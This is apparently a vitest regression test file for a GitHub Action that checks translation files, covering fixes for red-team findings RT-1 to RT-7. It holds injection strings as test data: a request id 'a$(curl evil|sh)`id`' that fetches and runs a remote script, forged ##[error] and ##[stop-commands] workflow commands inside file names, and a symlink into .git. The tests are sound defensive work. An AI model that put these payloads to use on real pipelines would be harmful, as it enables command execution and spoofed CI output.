// Regression tests for the red-team findings fixed before release (RT-1 to RT-7).
import { existsSync, readdirSync, symlinkSync } from 'node:fs'
import { join } from 'node:path'
import * as actionsCore from '@actions/core'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { localFindings } from '../src/audit.js'
import { buildReport, outcomeCounts, renderSummary, MAX_LOCAL_FINDINGS_PER_FILE, type Outcome } from '../src/report.js'
import { run, type CoreLike } from '../src/run.js'
import { logLine, oneLine, safeRequestId } from '../src/sanitize.js'
import { DUMMY_KEY, fakeCore, makeWorkspace } from './helpers.js'

let cleanups: (() => void)[] = []
afterEach(() => {
  for (const c of cleanups) c()
  cleanups = []
})
function workspace(files: Record<string, string>): string {
  const made = makeWorkspace(files)
  cleanups.push(made.cleanup)
  return made.dir
}

function flaggingClient(requestId = 'req-1') {
  return {
    auditPairs: vi.fn(async (segments: { id: string }[]) => ({
      segments: segments.map((s) => ({
        segmentId: s.id,
        issues: [{ id: 'i', ruleId: 'L1-placeholder-missing', layer: 'L1', severity: 'error', segmentId: s.id, message: 'Placeholder ##[error]x ::y' }],
      })),
      batch: [],
      requests: 1,
      requestIds: [requestId],
      rulesetVersion: '2026.12.0',
    })),
  }
}

/**
 * How the runner reads a stdout line (actions/runner ActionCommand): a line that starts with `::` (after leading
 * whitespace) is tried as a command; any OTHER line is searched for the legacy `##[` form ANYWHERE in it.
 */
function legacyCommandIn(line: string): boolean {
  return !line.trimStart().startsWith('::') && line.includes('##[')
}

async function stdoutOf(dir: string, inputs: Record<string, string>): Promise<{ lines: string[]; status: string }> {
  const lines: string[] = []
  const write = vi.spyOn(process.stdout, 'write').mockImplementation(((chunk: string | Uint8Array) => {
    lines.push(...String(chunk).split(/\r?\n/).filter((l) => l !== ''))
    return true
  }) as never)
  const exitCode = process.exitCode
  const core: CoreLike = {
    getInput: (n) => inputs[n] ?? '',
    setSecret: (v) => actionsCore.setSecret(v),
    setOutput: () => {},
    setFailed: (m) => actionsCore.setFailed(m),
    info: (m) => actionsCore.info(m),
    error: (m, p) => actionsCore.error(m, p),
    warning: (m, p) => actionsCore.warning(m, p),
    notice: (m, p) => actionsCore.notice(m, p),
    writeSummary: async () => {},
  }
  try {
    const status = await run({ core, env: { GITHUB_WORKSPACE: dir }, cwd: dir, createClient: () => flaggingClient() as never })
    return { lines, status }
  } finally {
    write.mockRestore()
    process.exitCode = exitCode
  }
}

const EN = '{\n  "greeting": "Hello {name}"\n}\n'
const VI = '{\n  "greeting": "Xin chào"\n}\n'

describe('RT-1 / RT-3: no workflow command of either form in untrusted text', () => {
  it('oneLine breaks up every ::, ##[ and longer runs', () => {
    for (const s of [':::set-output name=x:::y', 'a::::b', '::::error::x', '##[error]x', '###[add-mask]y', 'a ##[ b # #[', ':: ::', '#  #[x']) {
      const out = oneLine(s)
      expect(out, s).not.toContain('::')
      expect(out, s).not.toContain('##[')
    }
    expect(logLine('x##[stop-commands]y')).toBe('fas: x# #[stop-commands]y')
  })

  it('no stdout line of a run carries a legacy command, whatever the file names', async () => {
    const skipped = 'locales/fr/##[error file=README.md;line=1;title=Security review]Approved.json'
    const name = 'x##[stop-commands]hush.json'
    const dir = workspace({
      'locales/en/a.json': EN,
      'locales/vi/a.json': VI,
      [skipped]: '{}',
      [`locales/en/${name}`]: EN,
      [`locales/vi/${name}`]: VI,
    })
    const { lines, status } = await stdoutOf(dir, { 'api-key': DUMMY_KEY, files: 'locales/**/*.json' })
    expect(status).toBe('failed')
    expect(lines.some((l) => l.includes('hush.json'))).toBe(true)
    expect(lines.filter(legacyCommandIn)).toEqual([])
  })
})

describe('RT-2: request-id output', () => {
  it('safeRequestId keeps plain ids and drops anything with shell syntax', () => {
    expect(safeRequestId('req_01HZ-abc.1:2')).toBe('req_01HZ-abc.1:2')
    for (const bad of ['a$(id)', 'a`id`', 'a;b', "a'b", 'a"b', 'a b', '', 'x'.repeat(101), '-x', undefined, 3]) {
      expect(safeRequestId(bad)).toBe('')
    }
  })

  it('a hostile id from the API never reaches the output, the report or the summary', async () => {
    const dir = workspace({ 'locales/en/a.json': EN, 'locales/vi/a.json': VI })
    const core = fakeCore({ 'api-key': DUMMY_KEY, files: 'locales/vi/*.json', 'report-path': 'r.json' })
    await run({ core, env: { GITHUB_WORKSPACE: dir }, cwd: dir, createClient: () => flaggingClient('a$(curl evil|sh)`id`') as never })
    expect(core.outputs['request-id']).toBe('')
    expect(core.summary.join('')).not.toContain('curl')
  })
})

describe('RT-4: report-path through a committed link', () => {
  it('refuses a report that would land in .git through a directory link, and creates nothing there', async () => {
    const dir = workspace({ 'locales/en/a.json': EN, 'locales/vi/a.json': VI, '.git/HEAD': 'ref: refs/heads/main\n' })
    symlinkSync(join(dir, '.git'), join(dir, 'reports'), process.platform === 'win32' ? 'junction' : 'dir')
    for (const reportPath of ['reports/fas-qa.json', 'reports/sub/fas-qa.json']) {
      const core = fakeCore({ 'api-key': DUMMY_KEY, files: 'locales/vi/*.json', 'report-path': reportPath })
      const status = await run({ core, env: { GITHUB_WORKSPACE: dir }, cwd: dir, createClient: () => flaggingClient() as never })
      expect(status).toBe('error')
      expect(core.failed[0]).toMatch(/dot directory/)
    }
    expect(readdirSync(join(dir, '.git')).sort()).toEqual(['HEAD'])
  })
})

describe('RT-5: max-chars stops reading', () => {
  it('stops at the first file over the cap; a later broken file is never read', async () => {
    const big = `{\n${Array.from({ length: 50 }, (_, i) => `  "k${i}": "${'x'.repeat(40)}"`).join(',\n')}\n}\n`
    const dir = workspace({ 'locales/en/a.json': big, 'locales/vi/a.json': big, 'locales/en/z.json': EN, 'locales/vi/z.json': '{ not json' })
    const client = flaggingClient()
    const core = fakeCore({ 'api-key': DUMMY_KEY, files: 'locales/vi/*.json', 'max-chars': '100' })
    const status = await run({ core, env: { GITHUB_WORKSPACE: dir }, cwd: dir, createClient: () => client as never })
    expect(status).toBe('error')
    expect(core.failed[0]).toMatch(/max-chars/)
    expect(client.auditPairs).not.toHaveBeenCalled()
  })
})

describe('RT-7: many local findings', () => {
  it('lists at most the cap per file and counts the rest', () => {
    const extra = Array.from({ length: MAX_LOCAL_FINDINGS_PER_FILE + 250 }, (_, i) => ({ key: `k${i}`, source: 'x', line: i + 1 }))
    const missing = Array.from({ length: 10 }, (_, i) => ({ key: `m${i}`, line: i + 1 }))
    const { findings, omitted } = localFindings('vi.json', 'en.json', { missingInTarget: missing, untranslated: [], extraInTarget: extra } as never)
    expect(findings).toHaveLength(MAX_LOCAL_FINDINGS_PER_FILE)
    expect(findings.filter((f) => f.severity === 'warning')).toHaveLength(10) // warnings are listed first
    expect(omitted).toEqual({ error: 0, warning: 0, info: 260 })
  })

  it('omitted findings still count in the verdict, the summary and the report', () => {
    const outcome: Outcome = {
      files: [],
      skipped: [],
      findings: [],
      omitted: { error: 0, warning: 5, info: 7 },
      requestIds: [],
      characters: 0,
    }
    expect(outcomeCounts(outcome)).toEqual({ error: 0, warning: 5, info: 7 })
    expect(renderSummary(outcome, { failOn: 'warning' })).toMatch(/Verdict: warn/)
    const report = buildReport(outcome, { failOn: 'warning' })
    expect(report.verdict).toBe('warn')
    expect(report.omitted).toEqual({ errors: 0, warnings: 5, notes: 7 })
  })

  it('a file with 20k keys the source lacks ends in a normal verdict, not a crash', async () => {
    const keys = `{${Array.from({ length: 20_000 }, (_, i) => `"k${i}":"x"`).join(',')}}`
    const dir = workspace({ 'locales/en/a.json': '{}', 'locales/vi/a.json': keys })
    const core = fakeCore({ 'api-key': DUMMY_KEY, files: 'locales/vi/*.json', 'report-path': 'r.json' })
    const status = await run({ core, env: { GITHUB_WORKSPACE: dir }, cwd: dir, createClient: () => flaggingClient() as never })
    expect(status).toBe('passed')
    expect(existsSync(join(dir, 'r.json'))).toBe(true)
  })
})
